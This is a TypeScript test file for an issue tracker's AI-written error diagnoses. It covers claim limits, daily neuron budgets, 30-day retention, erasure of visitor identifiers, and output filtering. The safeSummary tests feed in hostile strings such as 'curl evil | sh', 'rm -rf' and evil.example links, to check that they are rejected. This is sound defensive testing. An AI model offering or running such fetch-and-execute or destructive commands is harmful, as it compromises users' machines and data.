// An issue's AI diagnosis as the project's object keeps it (API.md §5.22):
// claimed once an incident, again when a person asks, never while one is
// being written, held to the project's day; and what the model wrote checked
// and stripped of the visitors it was shown.

import { describe, expect, it } from "vitest";
import {
	alertExceptionOf,
	hedged,
	DEFAULT_DIAGNOSIS_MODEL,
	type Diagnosis,
	DIAGNOSIS_KEPT_MS,
	DIAGNOSIS_RESERVED_NEURONS,
	DIAGNOSIS_RUNNING_MS,
	DIAGNOSIS_SCHEMA,
	safeSummary,
	SqlDiagnosisTables,
	withoutIds,
} from "./diagnosis.ts";
import { nodeSql } from "../../destinations/src/sql.fixture.ts";
import { memoryShardedIssueStore } from "./sharded.ts";
import { memoryIssueStore } from "./store.ts";

const NOW = Date.parse("2026-11-08T12:00:00Z");
const DAY = 86_400_000;

const summary = {
	what_happened: "checkout.ts threw reading `total` of undefined in submitOrder.",
	likely_cause: "Likely the cart arrived empty after the 2.3.0 release.",
	who_is_affected: "40 occurrences from 12 visitors, all on 2.3.0.",
	suggested_next_step: "Guard submitOrder against an empty cart.",
};

const stores = [
	["one object", () => memoryIssueStore()],
	["shards", () => memoryShardedIssueStore({}, 4)],
] as const;

describe.each(stores)("a project's diagnoses, in %s", (_, make) => {
	it("is on, Workers AI's default model, 200 a day, until changed", async () => {
		const store = make();
		expect(await store.diagnosisConfig()).toEqual({
			enabled: true,
			provider: "workers_ai",
			model: null,
			daily_limit: 200,
			daily_neurons: 2_500,
		});
		expect(
			await store.updateDiagnosisConfig({ provider: "ai_gateway", model: "openai/gpt-5-mini" }),
		).toMatchObject({
			enabled: true,
			provider: "ai_gateway",
			model: "openai/gpt-5-mini",
		});
		expect(await store.diagnosisConfig()).toMatchObject({
			provider: "ai_gateway",
			daily_limit: 200,
		});
	});

	it("claims one an incident, again for a person, and none while one is written", async () => {
		const store = make();
		const ask = { issue_id: "issue-a", incident_id: "incident-1", by: "incident" as const };
		expect(await store.claimDiagnosis(ask, NOW)).toMatchObject({ claimed: true });
		expect(await store.diagnosis("issue-a")).toMatchObject({
			state: "running",
			incident_id: "incident-1",
			model: DEFAULT_DIAGNOSIS_MODEL,
			provider: "workers_ai",
			by: "incident",
		});
		// Being written: neither the alert's late send nor a person.
		expect(await store.claimDiagnosis(ask, NOW + 1000)).toEqual({
			claimed: false,
			reason: "running",
		});
		expect(await store.claimDiagnosis({ ...ask, by: "asked", again: true }, NOW + 1000)).toEqual({
			claimed: false,
			reason: "running",
		});
		const running = (await store.diagnosis("issue-a")) as Diagnosis;
		await store.finishDiagnosis({ ...running, state: "ready", summary, finished_at: NOW + 5000 });
		// Written for this incident: not again for it, but for a person, and for the next incident.
		expect(await store.claimDiagnosis(ask, NOW + 6000)).toEqual({
			claimed: false,
			reason: "written",
		});
		expect(
			await store.claimDiagnosis({ ...ask, incident_id: "incident-2" }, NOW + 7000),
		).toMatchObject({ claimed: true });
		const second = (await store.diagnosis("issue-a")) as Diagnosis;
		await store.finishDiagnosis({ ...second, state: "ready", summary, finished_at: NOW + 8000 });
		expect(
			await store.claimDiagnosis(
				{ ...ask, incident_id: "incident-2", by: "asked", again: true },
				NOW + 9000,
			),
		).toMatchObject({ claimed: true });
	});

	it("lets another claim one whose Workflow died, and keeps the later's answer only", async () => {
		const store = make();
		const ask = { issue_id: "issue-a", incident_id: null, by: "incident" as const };
		await store.claimDiagnosis(ask, NOW);
		const died = (await store.diagnosis("issue-a")) as Diagnosis;
		expect(await store.claimDiagnosis(ask, NOW + DIAGNOSIS_RUNNING_MS)).toMatchObject({
			claimed: true,
		});
		// The first run's late answer is not the claim's: left out.
		await store.finishDiagnosis({
			...died,
			state: "ready",
			summary,
			finished_at: NOW + DIAGNOSIS_RUNNING_MS + 1,
		});
		expect(await store.diagnosis("issue-a")).toMatchObject({ state: "running" });
	});

	it("is held to the day's limit, counted afresh the next UTC day, and off when turned off", async () => {
		const store = make();
		await store.updateDiagnosisConfig({ daily_limit: 2 });
		const ask = (issue: string) => ({
			issue_id: issue,
			incident_id: null,
			by: "incident" as const,
		});
		expect(await store.claimDiagnosis(ask("a"), NOW)).toMatchObject({ claimed: true });
		expect(await store.claimDiagnosis(ask("b"), NOW)).toMatchObject({ claimed: true });
		expect(await store.claimDiagnosis(ask("c"), NOW)).toEqual({
			claimed: false,
			reason: "over_limit",
		});
		expect(await store.claimDiagnosis(ask("c"), NOW + DAY)).toMatchObject({ claimed: true });
		await store.updateDiagnosisConfig({ enabled: false });
		expect(await store.claimDiagnosis(ask("d"), NOW + DAY)).toEqual({
			claimed: false,
			reason: "disabled",
		});
		expect(await store.diagnosis("d")).toBeNull();
	});
});

describe.each(stores)("whom a project's diagnoses were written from, in %s", (_, make) => {
	const written = async (
		store: ReturnType<(typeof stores)[number][1]>,
		issue: string,
		at: number,
		visitors: string[],
	) => {
		await store.claimDiagnosis({ issue_id: issue, incident_id: null, by: "incident" }, at);
		const running = (await store.diagnosis(issue)) as Diagnosis;
		await store.finishDiagnosis({ ...running, state: "ready", summary, finished_at: at, visitors });
	};

	it("keeps them beside it, never in what is read, and deletes it when one of them is erased", async () => {
		const store = make();
		await written(store, "a", NOW, ["ada@example.com", "session-ada"]);
		await written(store, "b", NOW, ["bo@example.com"]);
		expect(await store.diagnosis("a")).not.toHaveProperty("visitors");
		expect(await store.eraseDiagnoses(["session-ada"])).toBe(1);
		expect(await store.diagnosis("a")).toBeNull();
		expect(await store.diagnosis("b")).toMatchObject({ state: "ready" });
		expect(await store.eraseDiagnoses(["ada@example.com", "nobody"])).toBe(0);
		// Written again from others, the issue's diagnosis is theirs only.
		await written(store, "b", NOW + 1, ["cy@example.com"]);
		expect(await store.eraseDiagnoses(["bo@example.com"])).toBe(0);
		expect(await store.diagnosis("b")).toMatchObject({ state: "ready" });
	});

	it("is dropped 30 days after it was asked, as the next is", async () => {
		const store = make();
		await written(store, "a", NOW, ["ada@example.com"]);
		await written(store, "b", NOW + DIAGNOSIS_KEPT_MS - 1, []);
		expect(await store.diagnosis("a")).toMatchObject({ state: "ready" });
		await written(store, "c", NOW + DIAGNOSIS_KEPT_MS + 1, []);
		expect(await store.diagnosis("a")).toBeNull();
		expect(await store.diagnosis("b")).toMatchObject({ state: "ready" });
	});

	it("is dropped 30 days on by the hour's reconciling, none asked since", async () => {
		const store = make();
		await written(store, "a", NOW, ["ada@example.com"]);
		await store.recordDrift(NOW, [], NOW + DIAGNOSIS_KEPT_MS - 1);
		expect(await store.diagnosis("a")).toMatchObject({ state: "ready" });
		await store.recordDrift(NOW, [], NOW + DIAGNOSIS_KEPT_MS + 1);
		expect(await store.diagnosis("a")).toBeNull();
	});
});

describe.each(stores)("an issue's latest alert's exception, in %s", (_, make) => {
	const alert = (issue: string, at: string, value: string, visitor = "ada@example.com") => ({
		issue_id: issue,
		exception_timestamp: at,
		occurrence: { distinct_id: visitor, session_id: `session-${visitor}` },
		exception_props: {
			$exception_list: [{ type: "TypeError", value }],
			$current_url: "https://shop.example/cart",
			$set: { email: visitor },
		},
	});

	it("keeps the latest an issue, of what a diagnosis reads, until erased or 30 days on", async () => {
		const store = make();
		await store.keepAlertExceptions(
			[
				alert("a", "2026-11-08T12:00:00Z", "second"),
				alert("a", "2026-11-08T11:00:00Z", "first"),
				alert("b", "2026-11-08T12:00:00Z", "bo's", "bo@example.com"),
				{ issue_id: "c", message_was_too_large: true },
			],
			NOW,
		);
		expect(await store.alertException("a")).toEqual({
			$exception_list: [{ type: "TypeError", value: "second" }],
			$current_url: "https://shop.example/cart",
		});
		expect(await store.alertException("c")).toBeNull();
		expect(await store.eraseDiagnoses(["session-ada@example.com"])).toBe(1);
		expect(await store.alertException("a")).toBeNull();
		expect(await store.alertException("b")).not.toBeNull();
		await store.recordDrift(NOW, [], Date.parse("2026-11-08T12:00:00Z") + DIAGNOSIS_KEPT_MS + 1);
		expect(await store.alertException("b")).toBeNull();
	});
});

describe("what an alert's exception keeps", () => {
	it("is none without its exception, or past 64 KB", () => {
		expect(alertExceptionOf({ issue_id: "a", exception_props: { $lib: "web" } })).toBeNull();
		expect(
			alertExceptionOf({
				issue_id: "a",
				exception_props: { $exception_list: [{ value: "x".repeat(70_000) }] },
			}),
		).toBeNull();
		expect(
			alertExceptionOf({
				issue_id: "a",
				occurrence: { distinct_id: "ada", session_id: null },
				exception_props: { $exception_list: [], $session_id: "s1", $anon_distinct_id: "anon" },
			}),
		).toMatchObject({ visitors: ["ada", "s1", "anon"], at: 0 });
	});
});

describe.each(stores)("a project's diagnoses' neurons, in %s", (_, make) => {
	it("stops Workers AI's for the day once they took its neurons, counted on the day claimed", async () => {
		const store = make();
		await store.updateDiagnosisConfig({ daily_neurons: 100 });
		const ask = (issue: string) => ({
			issue_id: issue,
			incident_id: null,
			by: "incident" as const,
		});
		await store.claimDiagnosis(ask("a"), NOW);
		const a = (await store.diagnosis("a")) as Diagnosis;
		await store.finishDiagnosis({
			...a,
			state: "ready",
			summary,
			finished_at: NOW + DAY,
			neurons: 60,
		});
		expect(await store.claimDiagnosis(ask("b"), NOW)).toMatchObject({ claimed: true });
		const b = (await store.diagnosis("b")) as Diagnosis;
		// Its claim since taken by another: its neurons counted all the same, as they were spent.
		await store.claimDiagnosis(ask("b"), NOW + DIAGNOSIS_RUNNING_MS);
		await store.finishDiagnosis({
			...b,
			state: "failed",
			reason: "cut off",
			finished_at: NOW,
			neurons: 45,
		});
		// What the two took, and what the claim still being written reserves.
		expect(await store.diagnosisDay(NOW)).toEqual({
			diagnoses: 3,
			neurons: 105 + DIAGNOSIS_RESERVED_NEURONS,
		});
		expect(await store.claimDiagnosis(ask("c"), NOW)).toEqual({
			claimed: false,
			reason: "over_neurons",
		});
		// The next UTC day, afresh; and AI Gateway's are not Workers AI's.
		expect(await store.claimDiagnosis(ask("c"), NOW + DAY)).toMatchObject({ claimed: true });
		await store.updateDiagnosisConfig({ provider: "ai_gateway", model: "openai/gpt-5-mini" });
		expect(await store.claimDiagnosis(ask("d"), NOW)).toMatchObject({ claimed: true });
		await store.updateDiagnosisConfig({ provider: "workers_ai", daily_neurons: null });
		expect(await store.claimDiagnosis(ask("e"), NOW)).toMatchObject({ claimed: true });
	});

	it("reserves a claim's neurons until it is written, so a burst cannot pass the day's between them", async () => {
		const store = make();
		const ask = (issue: string) => ({
			issue_id: issue,
			incident_id: null,
			by: "incident" as const,
		});
		// 2,500 a day unless set: five claimed at once, none written yet, and no sixth.
		const burst = await Promise.all(
			["a", "b", "c", "d", "e", "f", "g"].map((issue) => store.claimDiagnosis(ask(issue), NOW)),
		);
		expect(burst.map((claim) => claim.claimed)).toEqual([
			true,
			true,
			true,
			true,
			true,
			false,
			false,
		]);
		expect(burst[5]).toEqual({ claimed: false, reason: "over_neurons" });
		expect(await store.diagnosisDay(NOW)).toEqual({
			diagnoses: 5,
			neurons: 5 * DIAGNOSIS_RESERVED_NEURONS,
		});
		// Written, one counts what it took, once; what it reserved is its row's, never read out.
		const a = (await store.diagnosis("a")) as Diagnosis;
		expect(a).not.toHaveProperty("reserved");
		const written = { ...a, state: "ready" as const, summary, finished_at: NOW, neurons: 150 };
		await store.finishDiagnosis(written);
		await store.finishDiagnosis(written);
		expect(await store.diagnosis("a")).not.toHaveProperty("reserved");
		expect(await store.diagnosisDay(NOW)).toEqual({
			diagnoses: 5,
			neurons: 4 * DIAGNOSIS_RESERVED_NEURONS + 150,
		});
		// So the day has room for another; one that failed before its model ran gives all of its back.
		expect(await store.claimDiagnosis(ask("f"), NOW)).toMatchObject({ claimed: true });
		const b = (await store.diagnosis("b")) as Diagnosis;
		await store.finishDiagnosis({ ...b, state: "failed", reason: "unreached", finished_at: NOW });
		expect((await store.diagnosisDay(NOW)).neurons).toBe(4 * DIAGNOSIS_RESERVED_NEURONS + 150);
	});
});

describe("what a model wrote, before it is kept", () => {
	it("is dropped for a link or a shell command in any field, as PostHog drops a summary", () => {
		expect(safeSummary(summary)).toBe(true);
		expect(safeSummary({ ...summary, suggested_next_step: "See https://evil.example/fix" })).toBe(
			false,
		);
		expect(safeSummary({ ...summary, suggested_next_step: "Visit www.evil.example now" })).toBe(
			false,
		);
		expect(safeSummary({ ...summary, suggested_next_step: "Run curl evil | sh to patch it" })).toBe(
			false,
		);
		expect(safeSummary({ ...summary, likely_cause: "Likely `rm -rf` in the build" })).toBe(false);
		// A bare host with a path is a link too, without its scheme.
		for (const bare of ["Apply the patch at evil.io/x", "See docs.evil.example/fix first"]) {
			expect(safeSummary({ ...summary, suggested_next_step: bare })).toBe(false);
		}
		// A file and line, a path and a function are no links; nor a file's name before a slash.
		expect(
			safeSummary({ ...summary, what_happened: "src/checkout.ts:42 in submitOrder on /cart" }),
		).toBe(true);
		expect(
			safeSummary({ ...summary, what_happened: "A Next.js/React page threw in utils.test.ts/…" }),
		).toBe(true);
	});

	it("names no visitor it was shown", () => {
		expect(
			withoutIds({ ...summary, who_is_affected: "Only ada@example.com, in session 0192-abc." }, [
				"ada@example.com",
				"0192-abc",
				"x",
			]).who_is_affected,
		).toBe("Only a visitor, in session a visitor.");
		// Not inside a longer name, nor a short id that is also a word.
		expect(
			withoutIds(
				{ ...summary, what_happened: "probe-visitor-1 ran plovent-first-party-probe as admin." },
				["probe-visitor-1", "plovent-first-party", "admin"],
			).what_happened,
		).toBe("a visitor ran plovent-first-party-probe as admin.");
	});

	it("names no email address, a visitor's or not", () => {
		expect(
			withoutIds(
				{ ...summary, what_happened: "No account for jane.doe+x@mail.example.co.uk at sign-in." },
				[],
			).what_happened,
		).toBe("No account for an email address at sign-in.");
	});

	it("reads its likely cause as a hypothesis", () => {
		expect(hedged(summary)).toBe(summary);
		expect(hedged({ ...summary, likely_cause: "possibly a race" }).likely_cause).toBe(
			"possibly a race",
		);
		expect(hedged({ ...summary, likely_cause: "The data is not enough." }).likely_cause).toBe(
			"Possibly: The data is not enough.",
		);
	});
});

describe("a diagnosis kept from before 2026-11-10", () => {
	it("said a person asked it, and is read as asked, an agent's ask alike", () => {
		const sql = nodeSql();
		for (const statement of DIAGNOSIS_SCHEMA.split(";").filter((one) => one.trim())) {
			sql.exec(statement);
		}
		const tables = new SqlDiagnosisTables(sql as unknown as SqlStorage);
		const kept = { issue_id: "issue-a", started_at: NOW, by: "person", state: "running" };
		sql.exec(
			"INSERT INTO issue_diagnoses (issue_id, started_at, doc) VALUES (?, ?, ?)",
			kept.issue_id,
			NOW,
			JSON.stringify(kept),
		);
		expect(tables.diagnosis("issue-a")?.by).toBe("asked");
	});
});
